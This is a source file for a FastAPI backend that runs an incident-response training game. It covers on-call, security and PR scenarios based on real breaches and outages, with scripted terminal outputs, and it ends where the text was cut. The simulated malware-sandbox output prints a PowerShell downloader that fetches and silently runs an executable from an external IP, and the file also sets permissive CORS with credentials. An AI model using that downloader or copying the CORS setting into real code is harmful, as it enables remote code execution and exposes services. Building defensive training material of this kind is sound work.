"""
Syn5ergy v4 - Distributed Emergent Simulation Orchestrator
"""
from fastapi import FastAPI, HTTPException, Depends
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from typing import Optional, List, Dict, Any
import time
import json
import os

from ai_client import ask_ai
from engine.state_manager import StateManager
from engine.parser import CommandParser
from engine.classifier import CommandClassifier
from engine.discovery_engine import DiscoveryEngine
from engine.consequence_engine import ConsequenceEngine
from engine.metrics_engine import MetricsEngine
from engine.output_renderer import OutputRenderer
from engine.plan_engine import PlanEngine
from engine.trust_engine import TrustEngine
from engine.stakeholder_engine import StakeholderEngine, AGENT_PERSONAS
from engine.branch_engine import BranchEngine
from engine.simulation_orchestrator import SimulationOrchestrator
from engine.noise_engine import NoiseEngine
from engine.mutation_applier import MutationApplier
from engine.kernel_invariants import KernelInvariants

app = FastAPI(title="Syn5ergy Emergent Simulator", version="5.0.0")
API_VERSION = "1.0.0"

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

class ModelManager:
    def generate(self, system_prompt: str, user_prompt: str, history: Optional[List[Dict[str, Any]]] = None, max_tokens: int = 150) -> str:
        messages = [{"role": "system", "content": system_prompt}]
        if history:
            for item in history[-4:]:
                messages.append({"role": item.get("role", "user"), "content": item.get("content", "")})
        messages.append({"role": "user", "content": user_prompt})
        response = ask_ai(messages)
        if "JSON" in system_prompt.upper():
            clean_res = response.strip()
            if clean_res.startswith("```json"):
                clean_res = clean_res[7:]
            if clean_res.endswith("```"):
                clean_res = clean_res[:-3]
            return clean_res.strip()
        return response

llama_mgr = ModelManager()

def load_scenarios():
    base_dir = os.path.dirname(os.path.abspath(__file__))
    base_path = os.path.join(base_dir, "scenarios")
    scenarios = {"oncall": [], "security": [], "comms": []}
    mapping = {"swe": "oncall", "cybersecurity": "security", "pr": "comms"}
    required_fields = ["id", "title", "severity"]

    for folder, role_key in mapping.items():
        folder_path = os.path.join(base_path, folder)
        if not os.path.exists(folder_path): continue
        for filename in os.listdir(folder_path):
            if not filename.endswith(".json"): continue
            file_path = os.path.join(folder_path, filename)
            try:
                with open(file_path, "r", encoding="utf-8") as f:
                    data = json.load(f)
                missing = [field for field in required_fields if field not in data]
                if missing: continue
                scenarios[role_key].append(data)
            except Exception: pass
    return scenarios

SCENARIOS = load_scenarios()

class AgentChatRequest(BaseModel):
    agent: str  
    situation: str
    scenario_id: str
    user_message: str
    history: List[dict] = []
    is_plan: bool = False

class TerminalCommandRequest(BaseModel):
    command: str
    scenario_id: str
    role: str
    current_state: dict

class RegisterRequest(BaseModel):
    username: str
    password: str
    name: str

class LoginRequest(BaseModel):
    username: str
    password: str

class PostmortemRequest(BaseModel):
    scenario_id: str
    actions: List[str]
    timeline: List[str]
    score: Optional[int] = 0
    role: Optional[str] = "oncall"
    scenario_title: Optional[str] = ""
    scenario_service: Optional[str] = ""
    scenario_severity: Optional[str] = ""
    scenario_description: Optional[str] = ""
    successful_actions: Optional[List[str]] = []
    failed_actions: Optional[List[str]] = []
    discoveries: Optional[List[str]] = []

class ScoreSubmitRequest(BaseModel):
    scenario_id: str
    role: str
    score: int
    time_taken: int
    username: str

class BroadcastRequest(BaseModel):
    logs: Optional[List[str]] = []
    scenario_id: Optional[str] = None

class SummarizeAlertsRequest(BaseModel):
    logs: List[str]

SCENARIO_BRIEFS = {
    # Cybersecurity (security)
    "solarwinds_supply_chain": "A rogue state-sponsored actor has injected a malicious backdoor into our core platform update pipeline. Active telemetry indicates systematic data exfiltration from primary AD vaults.",
    "target_retail_breach": "A point-of-sale terminal network compromise has leaked customer transaction data. Intruders are actively routing scraped track-2 credentials to external command servers.",
    "uber_mfa_attack": "An active intruder is spamming a contractor with Duo MFA push alerts. Forensics indicates a VPN gateway breach from an anomalous host IP.",
    "equifax_breach": "An unpatched Apache Struts vulnerability has exposed primary consumer databases. Threat actors are running bulk data queries on sensitive records.",
    "colonial_pipeline_ransomware": "Ransomware infection active on the IT domain. Forensic analysts trace entry to an inactive legacy VPN gateway. SCADA network exposure risk is critical.",

    # PR / Comms (comms)
    "boeing_737max_crisis": "Leaked internal emails reveal critical MCAS flight software warnings were bypassed. With flight groundings looming and public fury rising, you must navigate Boeing's survival.",
    "ghc_crisis": "A controversial corporate statement on diversity and meritocracy made during the GHC keynote has gone viral on social media, triggering attendee backlash and interview cancellations.",
    "pepsi_ad_backlash": "PepsiCo is facing national outrage after releasing a tone-deaf commercial co-opting civil rights protests. Brands and minority groups are calling for a total boycott.",
    "samsung_note7_recall": "Thermal runaway battery defects are causing the flagship Note 7 to combust in passenger hands. The FAA has banned all devices, creating a multi-billion dollar recall emergency.",
    "united_airlines_crisis": "A video of airport security violently dragging a concussed passenger from an overbooked flight has reached 100M views. Stock is in free-fall as boycott hashtags trend globally.",
    "volkswagen_dieselgate": "Regulators have extracted defeat-device code designed to cheat clean diesel EPA emissions tests. Volkswagen faces catastrophic criminal fraud charges and executive purges.",

    # On-Call SWE (oncall)
    "aws_s3_outage": "US-EAST-1 storage subsystem is experiencing catastrophic volume routing failure.",
    "cloudflare_global_outage": "A routine regex routing rule update has accidentally triggered 100% CPU saturation on our global edge nodes, dropping 50% of global HTTP web traffic.",
    "facebook_bgp_outage": "A core router configuration command has severed primary DNS peering routes. Global autonomous system paths are unmapped, locking teams out of physical datacenters.",
    "gitlab_database_deletion": "A tired night-shift sysadmin ran a recursive remove command on the primary Postgres directory. Multi-terabyte production database backups are corrupt or out-of-date.",
    "knight_capital_disaster": "A legacy code deployment has revived a dead automated market-maker routing engine, triggering high-frequency buy orders that are burning $10M per minute.",
    "payments_retry_storm": "Payment retries are overwhelming the database after a failed deployment."
}

@app.get("/scenarios/{role}")
def get_scenarios(role: str):
    scenarios = SCENARIOS.get(role, [])
    res = []
    for s in scenarios:
        s_id = s["id"]
        brief_val = s.get("brief", "")
        if not brief_val:
            brief_val = SCENARIO_BRIEFS.get(s_id, "")
        
        description_val = s.get("description", "")
        if not description_val:
            description_val = s.get("storyIntro", "")
        if not description_val:
            description_val = brief_val
            
        res.append({
            "id": s_id,
            "title": s["title"],
            "severity": s["severity"],
            "service": s.get("service", "Unknown"),
            "description": description_val,
            "brief": brief_val
        })
    return res

@app.get("/scenarios/{role}/{scenario_id}")
def get_scenario(role: str, scenario_id: str):
    s = StateManager.load_scenario(scenario_id, SCENARIOS)
    if not s: raise HTTPException(404, "Scenario not found")
    if "brief" not in s or not s["brief"]:
        s["brief"] = SCENARIO_BRIEFS.get(scenario_id, "")
    if "description" not in s or not s["description"]:
        s["description"] = s.get("storyIntro", "") or s.get("brief", "")
    return s

@app.post("/terminal/init-state/{scenario_id}")
def initialize_incident_tracker(scenario_id: str):
    state_key = StateManager.initialize_session(scenario_id)
    state = StateManager.get_state(scenario_id)
    scenario = StateManager.load_scenario(scenario_id, SCENARIOS)
    
    # Initialize health realistically based on severity
    if scenario:
        sev = scenario.get("severity", "SEV1")
        if sev == "SEV0":
            state.infrastructure["health"] = 25
            state.stakeholders["confidence"] = 30
        elif sev == "SEV1":
            state.infrastructure["health"] = 45
            state.stakeholders["confidence"] = 50
        elif sev == "SEV2":
            state.infrastructure["health"] = 65
            state.stakeholders["confidence"] = 70
            
    StateManager.save_state(state)
    return {"status": "State initialized", "key": state_key}

# ─── DETERMINISTIC SCENARIO CONFIGS FOR DEMO ROBUSTNESS ───────────────────────

PR_DETERMINISTIC_RESPONSES = {
    "ghc_crisis": {
        "apology": (
            "Associated Press: While GHC organizers acknowledge your public apology, many are calling it 'too little, too late.' "
            "How do you respond to allegations that your recruitment pipeline is fundamentally rigged against minority engineers?\n"
            "[ALERT] PR Lead: The apology calmed the immediate protests at our booth, but tech forums are dissecting the statement word-by-word. We need an audit announcement now!"
        ),
        "defend": (
            "Bloomberg: Industry leaders are slamming your refusal to acknowledge bias, calling your meritocracy stance an insult to diversity. "
            "Sponsors are threatening immediate boycotts. Will you retract this statement?\n"
            "[PANIC MSG] CEO: The board is furious! Apologizing or auditing is the only way we stop the bleeding. Retract this immediately!"
        )
    },
    "boeing_737max_crisis": {
        "apology": (
            "CNBC: Aviation safety advocates and victims' families are rejecting your apology, demanding to know why flight tests were rushed. "
            "Will Boeing agree to a full, independent audit of the MCAS codebase?\n"
            "[ALERT] PR Lead: Apologizing has shifted the news cycle to our software testing process. Shareholders are nervous, but the regulators are slightly less hostile."
        ),
        "defend": (
            "Reuters: The FAA has threatened to halt Max production indefinitely after your defensive comments. "
            "Leaked emails show you knew about the MCAS sensor flaws. How do you defend that?\n"
            "[PANIC MSG] CEO: Groundings are being extended globally! Denying responsibility is destroying our enterprise value. Fix this!"
        )
    },
    "pepsi_ad_backlash": {
        "apology": (
            "Associated Press: Activists are calling your apology hollow. If the company is truly sorry, will you pull the ad immediately and "
            "agree to an external audit of your creative approval pipeline?\n"
            "[ALERT] PR Lead: We pulled the ad and apologized, but the social boycott tag #BoycottPepsi is still trending at #1 worldwide."
        ),
        "defend": (
            "TechCrunch: The defense of your commercial as a 'message of unity' has triggered double the backlash. "
            "Sponsors and celebrity influencers are publicly terminating their Pepsi contracts. What is your next move?\n"
            "[PANIC MSG] CEO: Retailers are removing our products from shelves! Pull the ad immediately and issue a full apology!"
        )
    },
    "samsung_note7_recall": {
        "apology": (
            "Wall Street Journal: Standard apologizing is not stopping battery combustions. "
            "Will Samsung commit to an absolute recall and full hardware teardown audit of all sold devices?\n"
            "[ALERT] PR Lead: The apology shows we are taking it seriously, but we need to announce a multi-billion dollar safety replacement program to survive."
        ),
        "defend": (
            "Reuters: Aviation authorities have issued strict warnings and banned Note 7s on all domestic flights after you downplayed the battery fires. "
            "Are you placing passenger lives at risk to protect your stock price?\n"
            "[PANIC MSG] CEO: The FAA ban is catastrophic! If we keep denying or downplaying, we will be barred from global commerce. Announce the recall!"
        )
    },
    "united_airlines_crisis": {
        "apology": (
            "NBC News: Travelers are calling your apology 'PR clean-up,' noting you blamed the passenger for being 'disruptive.' "
            "Will you announce a formal audit of customer service protocols and a ban on involuntary passenger removal?\n"
            "[ALERT] PR Lead: Apologizing is not working because the dragging video is too vivid. We need to commit to a total policy audit."
        ),
        "defend": (
            "Bloomberg: United stock plunges another 6% as you defend airport security procedures. "
            "Why is United prioritizing seating capacity over basic passenger safety and human dignity?\n"
            "[PANIC MSG] CEO: The public outrage is completely out of control! Stop defending security. We need a massive retraction and a full policy audit."
        )
    },
    "volkswagen_dieselgate": {
        "apology": (
            "Reuters: Regulators reject your apology as empty PR, stating you purposefully cheated emissions standards. "
            "Will you submit all engine management firmware for independent auditing and accept full criminal liability?\n"
            "[ALERT] PR Lead: Apologizing has legally exposed us, but it is the only way the EPA will negotiate any compliance pathway."
        ),
        "defend": (
            "Wall Street Journal: German prosecutors are threatening to seize corporate assets after your defensive comments. "
            "How do you justify installing defeat devices in over 11 million clean-diesel vehicles?\n"
            "[PANIC MSG] CEO: Several executives are being subpoenaed. Defending this code is suicide. We must cooperate and order the audit!"
        )
    }
}

SRE_ROLLBACK_DATA = {
    "payments_retry_storm": {
        "culprit_pr": "PR #381",
        "stable_pr": "PR #380",
        "file": "src/payments/gateway.py",
        "service": "payments-service"
    },
    "aws_s3_outage": {
        "culprit_pr": "PR #422",
        "stable_pr": "PR #421",
        "file": "configs/s3_routing.yaml",
        "service": "s3-volume-router"
    },
    "cloudflare_global_outage": {
        "culprit_pr": "PR #510",
        "stable_pr": "PR #509",
        "file": "nginx/waf_rules.conf",
        "service": "cloudflare-edge-router"
    },
    "facebook_bgp_outage": {
        "culprit_pr": "PR #789",
        "stable_pr": "PR #788",
        "file": "configs/bgp_peers.cfg",
        "service": "bgp-peering-gateway"
    },
    "gitlab_database_deletion": {
        "culprit_pr": "PR #901",
        "stable_pr": "PR #900",
        "file": "scripts/db_cleanup.sh",
        "service": "postgres-statefulset"
    },
    "knight_capital_disaster": {
        "culprit_pr": "PR #1044",
        "stable_pr": "PR #1043",
        "file": "src/trading/router.cpp",
        "service": "trading-router"
    }
}

@app.post("/terminal/evaluate")
async def evaluate_command(req: TerminalCommandRequest):
    scenario = StateManager.load_scenario(req.scenario_id, SCENARIOS)
    if not scenario: raise HTTPException(404, "Scenario not found")
    state = StateManager.get_state(req.scenario_id)
    
    parsed_cmd = CommandParser.parse(req.command)
    classification = CommandClassifier.classify(parsed_cmd)
    
    # Custom interactive game commands mapping
    cmd_clean = req.command.strip().lower()
    
    # Immediate diagnostic check formatting for high realism
    kubectl_pods_output = (
        "+------------------------------------+---------+-------------------+----------+------+\n"
        "| POD NAME                           | READY   | STATUS            | RESTARTS | AGE  |\n"
        "+------------------------------------+---------+-------------------+----------+------+\n"
        "| payments-api-5c74fb9f8-x4b22       | 1/1     | Running           | 0        | 14m  |\n"
        "| auth-deployment-8d419bc3-8w2n9     | 0/1     | CrashLoopBackOff  | 14       | 14m  |\n"
        "| postgres-statefulset-0             | 1/1     | Running (Blocked) | 0        | 32d  |\n"
        "| redis-cache-bf856da2-k9m1b         | 0/1     | OOMKilled         | 3        | 8m   |\n"
        "| ingress-gateway-7f94bc8a-m92p1     | 1/1     | Running           | 0        | 92d  |\n"
        "+------------------------------------+---------+-------------------+----------+------+\n"
    )
    
    kubectl_describe_auth = (
        "Name:           auth-deployment-8d419bc3-8w2n9\n"
        "Namespace:      production-payments\n"
        "Status:         Waiting: CrashLoopBackOff\n"
        "Last State:     Terminated (Reason: OOMKilled, Exit Code: 137)\n"
        "Ready:          False\n"
        "Restart Count:  14\n"
        "Events:\n"
        "  Type     Reason      Age                 From               Message\n"
        "  ----     ------      ---                 ----               -------\n"
        "  Warning  Failed      12m (x4 over 14m)   kubelet            Liveness probe failed: HTTP 503 connection timeout\n"
        "  Warning  BackOff     2m (x38 over 12m)   kubelet            Back-off restarting failed container\n"
        "  Warning  OOMKilled   45s                 node-controller    Pod evicted due to node memory pressure threshold exceed\n"
    )

    kubectl_logs_postgres = (
        "2026-05-22T23:31:02.190Z [WARNING] postgres-statefulset-0: connection pool nearing capacity (98/100).\n"
        "2026-05-22T23:31:03.450Z [FATAL] remaining connection slots are reserved for non-replication superuser connections\n"
        "2026-05-22T23:31:04.912Z [ERROR] could not accept new connection: Too many open files (request traffic jam on database slots)\n"
        "2026-05-22T23:31:05.104Z [TRACE] transaction block waits: payments_records exclusive locks held by pid 1530.\n"
        "2026-05-22T23:31:06.820Z [CRITICAL] Upstream client connections retrying continuously (infinite loop retry storm active)\n"
    )

    kubectl_events = (
        "LAST SEEN   TYPE      REASON             OBJECT                            MESSAGE\n"
        "14m         Normal    Scheduled          pod/payments-api-5c74             Successfully assigned default/payments-api to node-1\n"
        "12m         Warning   FailedLiveness     pod/auth-deployment-8d41          Liveness probe failed: HTTP 503 Connection Timeout\n"
        "8m          Warning   OOMKilled          pod/redis-cache-bf85              Container redis-cache OOM terminated due to memory pressure\n"
        "2m          Warning   BackOff            pod/auth-deployment-8d41          Back-off restarting failed container auth-deployment\n"
    )

    # Intent vs Outcome (Prerequisites check)
    prereqs = scenario.get("intent_prerequisites", {})
    intent_failed = False
    intent_reason = ""
    for req_cmd, required_prev in prereqs.items():
        if req_cmd in parsed_cmd:
            if not any(prev in action for action in state.discovery["executed_actions"] for prev in required_prev):
                intent_failed = True
                intent_reason = f"CRITICAL FAILURE: Attempted {req_cmd} without first ensuring {required_prev[0]}."
                break
                
    import uuid
    intent_id = str(uuid.uuid4())
    
    priority = "catastrophic" if classification == "destructive" else "high" if classification == "recovery" else "normal"
    urgency = 0.9 if classification == "recovery" else 0.5
    coordination = state.stakeholders["beliefs"]["alignment"]
    
    intent = {
        "id": intent_id,
        "actor": "player",
        "action": classification,
        "target": parsed_cmd,
        "inferred_goal": f"Execute {parsed_cmd}",
        "urgency": urgency,
        "confidence": state.stakeholders["confidence"] / 100.0,
        "coordination_level": coordination,
        "intent_failed": intent_failed,
        "intent_reason": intent_reason,
        "priority": priority
    }
    
    from engine.state_operations import StateOperations
    StateOperations.enqueue_intent(state, intent)
    
    output = ""
    state_changes = {}
    
    if intent_failed:
        output = f"[WARNING] Command execution blocked.\nReason: {intent_reason}"
    else:
        # Record diagnostics
        if classification == "diagnostic":
            if parsed_cmd not in state.discovery["executed_actions"]:
                state.discovery["executed_actions"].append(parsed_cmd)
        
        # Cybersecurity Role Command Evaluator
        if req.role == "security" or req.role == "cybersecurity":
            cmd_clean = req.command.strip().lower()
            output = ""
            outcome = "good"
            state_changes = {}

            if "vpn-session-manager terminate" in cmd_clean:
                user = "contractor.user@uber.com" if "contractor.user" in cmd_clean else "vpn_darkside" if "vpn_darkside" in cmd_clean else "compromised_user"
                output = (
                    f"VPN GATEWAY CONTROL:\n"
                    f"Command: vpn-session-manager terminate --user {user}\n"
                    f"STATUS: SUCCESS\n"
                    f"Action: Severing active IPSec tunnel and terminating VPN lease.\n"
                    f"Telemetry: Dynamic IP routing cleared. Active connections: 0."
                )
                state.discovery["executed_actions"].append("vpn_terminated")
                state.infrastructure["health"] = min(100, state.infrastructure["health"] + 25)
                state_changes = {"phase": "mitigation", "score": state.infrastructure["health"]}
                
            elif "duo-policy update" in cmd_clean or "mfa" in cmd_clean:
                output = (
                    "DUO ACCESS GATEWAY CONTROL:\n"
                    "Command: duo-policy update --policy-id mfa_default --enforce-number-match true\n"
                    "STATUS: SUCCESS\n"
                    "Action: Duo security threshold policies updated globally.\n"
                    "Telemetry: Number-matching challenge enforced. Auto-approve push notifications blocked."
                )
                state.discovery["executed_actions"].append("mfa_enforced")
                state.infrastructure["health"] = min(100, state.infrastructure["health"] + 25)
                state_changes = {"phase": "mitigation", "score": state.infrastructure["health"]}

            elif "thycotic-cli credentials rotate" in cmd_clean or "rotate" in cmd_clean:
                output = (
                    "THYCOTIC PAM SECURITY GATEWAY:\n"
                    "Command: thycotic-cli credentials rotate --id pam_admin_creds --length 32 --special-chars\n"
                    "STATUS: SUCCESS\n"
                    "Action: Security keys rotated. Generating high-entropy 32-character database connection secrets.\n"
                    "Telemetry: Upstream PAM connection strings updated. Previous administrative credentials invalidated."
                )
                state.discovery["executed_actions"].append("pam_rotated")
                state.infrastructure["health"] = min(100, state.infrastructure["health"] + 30)
                state_changes = {"phase": "recovery", "score": state.infrastructure["health"]}

            elif "isolate-network" in cmd_clean or "isolate_network" in cmd_clean:
                output = (
                    "NETWORK BOUNDARY ISOLATION SEPARATION:\n"
                    "Command: isolate_network IT_segment OT_segment\n"
                    "STATUS: SUCCESS\n"
                    "Action: Decoupling corporate domain segments and severing SCADA gateway connection bridge.\n"
                    "Telemetry: Boundary firewalls engaged. Zero packet exchange permitted between IT and physical OT networks."
                )
                state.discovery["executed_actions"].append("network_isolated")
                state.infrastructure["health"] = min(100, state.infrastructure["health"] + 35)
                state_changes = {"phase": "recovery", "score": state.infrastructure["health"]}

            elif "sandbox-analyze" in cmd_clean or "sandbox" in cmd_clean:
                output = (
                    "MALWARE SANDBOX ISOLATION ANALYSIS:\n"
                    "Command: sandbox-analyze --payload powershell_base64_payload\n"
                    "STATUS: COMPLETED\n"
                    "Deobfuscation Trace:\n"
                    "  [DECODED] $w = New-Object System.Net.WebClient;\n"
                    "  [DECODED] $w.DownloadFile('http://185.143.223.41/payload.exe', '$env:TEMP/sys.exe');\n"
                    "  [DECODED] Start-Process '$env:TEMP/sys.exe' -WindowStyle Hidden;\n"
                    "Forensic Isolation Signature: Hostile downloader payload pulling secondary crypto-miner and lateral scan nodes."
                )
                state.discovery["executed_actions"].append("sandbox_analyzed")
                state_changes = {"score": state.infrastructure["health"]}

            elif "vpn-session-manager list-active" in cmd_clean or "list-active" in cmd_clean:
                user = "vpn_darkside" if "colonial" in req.scenario_id else "contractor.user"
                ip = "93.184.216.34" if "colonial" in req.scenario_id else "185.143.223.41"
                output = (
                    "ACTIVE VPN Tunnels:\n"
                    "-----------------------------------------------------------------\n"
                    "USERNAME             IP ADDRESS       TUNNEL TYPE   DURATION\n"
                    f"{user:<20} {ip:<16} IPSec SSL    00:47:22\n"
                    "admin.defense        10.42.0.12       IPSec SSL    02:14:05\n"
                    "-----------------------------------------------------------------\n"
                    "Forensic Alert: Unauthorized external VPN gateway session detected."
                )
            elif "duo-auth logs" in cmd_clean or "duo-auth" in cmd_clean:
                output = (
                    "DUO ACCESS CONTROL LIST LOGS:\n"
                    "-----------------------------------------------------------------\n"
                    "TIMESTAMP            USER                 RESULT       METHOD\n"
                    "2026-05-22 14:22:47  contractor.user      DENIED       Push Alert\n"
                    "2026-05-22 14:22:49  contractor.user      DENIED       Push Alert\n"
                    "2026-05-22 14:22:51  contractor.user      DENIED       Push Alert\n"
                    "2026-05-22 14:23:01  contractor.user      APPROVED     Push Alert (fatigue lock bypass)\n"
                    "-----------------------------------------------------------------\n"
                    "Forensic Alert: Extreme MFA fatigue attack patterns confirmed."
                )
            elif "network_status" in cmd_clean or "network-status" in cmd_clean:
                output = (
                    "IT SEGMENT LOGICAL STATE:\n"
                    "Status: CRITICAL (95% Active Directory devices encrypted)\n"
                    "Active connections: 1 (compromised legacy VPN tunnel)\n"
                    "Alerts: Spanning-Tree lateral scan spikes targeting OT SCADA networks."
                )
            elif "pipeline_status" in cmd_clean or "pipeline-status" in cmd_clean or "shutdown-pipeline" in cmd_clean:
                output = (
                    "PHYSICAL OT PIPELINE PUMPING STATE:\n"
                    "Status: EMERGENCY_SHUTDOWN (Manual Lock)\n"
                    "Telemetry: Pumps locked at 0 PSI. Flow rate: 0 bbl/hr. Pumping suspended safely."
                )
            else:
                output = f"[Forensics CLI] Command '{req.command}' acknowledged. Diagnostic trace complete."

            # Append to timeline
            state.timeline["events"].append(f"Security Action: {req.command}")
            StateManager.save_state(state)

            return {
                "outcome": outcome,
                "points": 25 if "mitigation" in state_changes.get("phase", "") or "recovery" in state_changes.get("phase", "") else 5,
                "terminal_output": output,
                "state_changes": state_changes,
                "tick_id": state.timeline.get("tick_counter", 0)
            }

        # PR Role Handling for GHC & Other PR crises
        if req.role == "pr" or req.role == "comms":
            if req.command.startswith("pr_intent:"):
                intent_label = req.command.replace("pr_intent:", "").strip()
                state.timeline["events"].append(f"Public Statement: {intent_label}")
                
                reporter_response = ""
                cto_response = ""

                if "Deny" in intent_label:
                    state.stakeholders["beliefs"]["public_trust"] = max(5, state.stakeholders["beliefs"].get("public_trust", 45) - 35)
                    reporter_response = "Bloomberg: Technical community reacts with intense skepticism to your defense of the keynote. Protesters have gathered in front of the corporate booth."
                    cto_response = "[PANIC MSG] CEO: The university partners are extremely upset about our defensive tone! This is turning into a corporate disaster!"
                elif "Blame" in intent_label:
                    state.stakeholders["beliefs"]["public_trust"] = max(10, state.stakeholders["beliefs"].get("public_trust", 45) - 20)
                    reporter_response = "TechCrunch: Tech community reacts with intense anger to your defense of the keynote. Protesters have gathered in front of the corporate booth."
                    cto_response = "[ALERT] PR Lead: Defending the statement was parsed as doubling-down. We are getting roasted in internal Slack channels now!"
                elif "Apologize" in intent_label:
                    state.stakeholders["beliefs"]["public_trust"] = min(90, state.stakeholders["beliefs"].get("public_trust", 45) + 20)
                    reporter_response = "Associated Press: GHC attendees express appreciation for the transparent apology. However, sponsors still demand concrete recruitment audits before returning."
                    cto_response = "[BOARD ALERT] Legal: Apologizing has relieved protester pressure, but you just opened us up to direct civil liability for slot discrimination!"
                elif "Audit" in intent_label:
                    state.stakeholders["beliefs"]["public_trust"] = min(100, state.stakeholders["beliefs"].get("public_trust", 45) + 35)
                    reporter_response = "Reuters: Sponsors strongly praise the announcement of a third-party SRE recruitment pipeline audit. Crowds are dispersing peacefully."
                    cto_response = "[CHAT MSG] PR Lead: Perfect move! The independent audit buys us time to address structural recruiting mechanisms properly and support our booth staff."
                else:
                    reporter_response = "Associated Press: Can you provide concrete resolution targets?"

                output = reporter_response
                if cto_response:
                    output += "\n" + cto_response
                    
                state_changes = {
                    "phase": "mitigation" if "Audit" in intent_label or "Apologize" in intent_label else "escalation",
                    "score": int((state.stakeholders["beliefs"].get("public_trust", 45) * 0.7) + (state.infrastructure["health"] * 0.3))
                }
                    
            elif req.command.startswith("pr_custom:"):
                custom_text = req.command.replace("pr_custom:", "").strip()
                custom_clean = custom_text.lower()
                
                # Check for "no comment" first
                if "no comment" in custom_clean:
                    output = (
                        "CNBC ALERT: PR team refuses to comment on ongoing crisis! "
                        "Investors react with shock to complete media blackout.\n"
                        "[PANIC MSG] CEO: Refusing to comment is being parsed as an admission of guilt! Stock is tanking!"
                    )
                    state.stakeholders["beliefs"]["public_trust"] = max(5, state.stakeholders["beliefs"].get("public_trust", 45) - 25)
                    state.infrastructure["health"] = max(5, state.infrastructure["health"] - 20)
                    state_changes = {
                        "phase": "escalation",
                        "score": int((state.stakeholders["beliefs"].get("public_trust", 45) * 0.7) + (state.infrastructure["health"] * 0.3))
                    }
                else:
                    is_apology = any(w in custom_clean for w in ["apologize", "apology", "sorry", "regret", "remorse", "contrite", "responsibility", "mistake", "error"])
                    
                    scenario_id = req.scenario_id
                    sc_key = scenario_id if scenario_id in PR_DETERMINISTIC_RESPONSES else "ghc_crisis"
                    
                    if is_apology:
                        output = PR_DETERMINISTIC_RESPONSES[sc_key]["apology"]
                        state.stakeholders["beliefs"]["public_trust"] = min(100, state.stakeholders["beliefs"].get("public_trust", 45) + 15)
                        state.infrastructure["health"] = min(100, state.infrastructure["health"] + 10)
                        state_changes = {
                            "phase": "mitigation",
                            "score": int((state.stakeholders["beliefs"].get("public_trust", 45) * 0.7) + (state.infrastructure["health"] * 0.3))
                        }
                    else:
                        output = PR_DETERMINISTIC_RESPONSES[sc_key]["defend"]
                        state.stakeholders["beliefs"]["public_trust"] = max(5, state.stakeholders["beliefs"].get("public_trust", 45) - 25)
                        state.infrastructure["health"] = max(5, state.infrastructure["health"] - 15)
                        state_changes = {
                            "phase": "escalation",
                            "score": int((state.stakeholders["beliefs"].get("public_trust", 45) * 0.7) + (state.infrastructure["health"] * 0.3))
                        }
                
                state.timeline["events"].append(f"Custom Statement: {custom_text}")
            
            StateManager.save_state(state)
            return {
                "outcome": "good" if "Audit" in req.command or "Apologize" in req.command or ("pr_custom:" in req.command and any(w in req.command.lower() for w in ["apologize", "apology", "sorry", "regret", "remorse", "contrite", "responsibility", "mistake", "error"])) else "bad",
                "points": 10,
                "terminal_output": output,
                "state_changes": state_changes,
                "tick_id": state.timeline.get("tick_counter", 0)
            }

        # SRE INTERACTION AND CONSECTIVE BRANCHES
        # 1. Cordon Traffic command
        if "scale deployment ingress-gateway --replicas=0" in cmd_clean or "drain" in cmd_clean:
            state.discovery["executed_actions"].append("traffic_drained")
            state.infrastructure["latent_instability"] = max(0, state.infrastructure["latent_instability"] - 40)
            
            output = (
                "INGRESS CORDONED: ingress-gateway scaled to 0 replicas.\n"
                "STATUS: Incoming client transaction traffic drained completely.\n"
                "TELEMETRY: Upstream HTTP connection attempts dropped to 0/s. Database query queues resolving."
            )
            
            # Send bridge message
            state.timeline["events"].append("Traffic Drained Cordon applied.")
            state.stakeholders["beliefs"]["alignment"] = 0.9
            
            state_changes = {
                "phase": "mitigation",
                "score": 60
            }
            
        # 2. Restart PostgreSQL database
        elif "rollout restart statefulset postgres-statefulset" in cmd_clean or "restart_db" in cmd_clean:
            # Check if traffic has been drained first!
            if "traffic_drained" not in state.discovery["executed_actions"]:
                # Destructive branch: Retry Storm Cascade!
                state.infrastructure["latent_instability"] = 100
                state.infrastructure["health"] = max(10, state.infrastructure["health"] - 30)
                
                output = (
                    "CRITICAL FAILOVER ESCALATION: postgres-statefulset restarted prematurely.\n"
                    "STATUS: Catastrophic connection socket saturation active!\n"
                    "REASON: Upstream client retries continued pounding the gateway. Server threads locked up instantly.\n"
                    "TELEMETRY: pg_stat_activity shows 100/100 slots exhausted. redis-cache has been OOM evicted."
                )
                
                cto_panic = (
                    "[PANIC MSG] CTO: WHAT ARE YOU DOING?! You rebooted the database while thousands of active client retries were looping! "
                    "The infinite retry storm just surged and completely saturated all socket pools! We are completely down on secondary nodes now!"
                )
                output += "\n" + cto_panic
                state.timeline["events"].append("Premature database restart triggered retry storm cascade.")
                
                state_changes = {
                    "phase": "escalation",
                    "score": 25
                }
            else:
                # Clean recovery path!
                state.infrastructure["latent_instability"] = 0
                state.infrastructure["health"] = min(100, state.infrastructure["health"] + 45)
                
                output = (
                    "SUCCESS: postgres-statefulset rollout restart completed.\n"
                    "STATUS: Statefulset database rebooted cleanly under quiet cordoned window.\n"
                    "TELEMETRY: Available slots restored. Active connections dropped to 12/100."
                )
                
                cto_success = (
                    "CTO: Superb catch! Draining the gateway traffic first allowed PostgreSQL to reboot without getting bombarded. "
                    "All exclusive row locks are cleared. Let's restore gateway traffic to verify normal checkouts."
                )
                output += "\n" + cto_success
                state.timeline["events"].append("Database restarted cleanly under active traffic cordon.")
                
                state_changes = {
                    "phase": "recovery",
                    "score": 90
                }

        # 3. Rollback Dynamic Service
        elif "rollback" in cmd_clean:
            state.discovery["executed_actions"].append("rollback_triggered")
            sc_id = req.scenario_id
            rb_info = SRE_ROLLBACK_DATA.get(sc_id, SRE_ROLLBACK_DATA["payments_retry_storm"])
            
            stable_pr = rb_info["stable_pr"]
            service_name = rb_info["service"]
            file_name = rb_info["file"]
            
            # False Calm Trigger!
            if "traffic_drained" not in state.discovery["executed_actions"]:
                state.infrastructure["health"] = 70  # Temporarily looks good!
                state.infrastructure["latent_instability"] = 95  # Arm the detonation!
                output = (
                    f"ROLLBACK COMPLETED: {service_name} reverted to {stable_pr} ({file_name}).\n"
                    f"STATUS: Re-enabling standard configuration and system validation policies.\n"
                    f"TELEMETRY: Transient error rate drops to 12%. Latency falls to 800ms.\n"
                    f"CTO: Rollback successful. Metrics are stabilizing briefly. Let's monitor active thread saturation."
                )
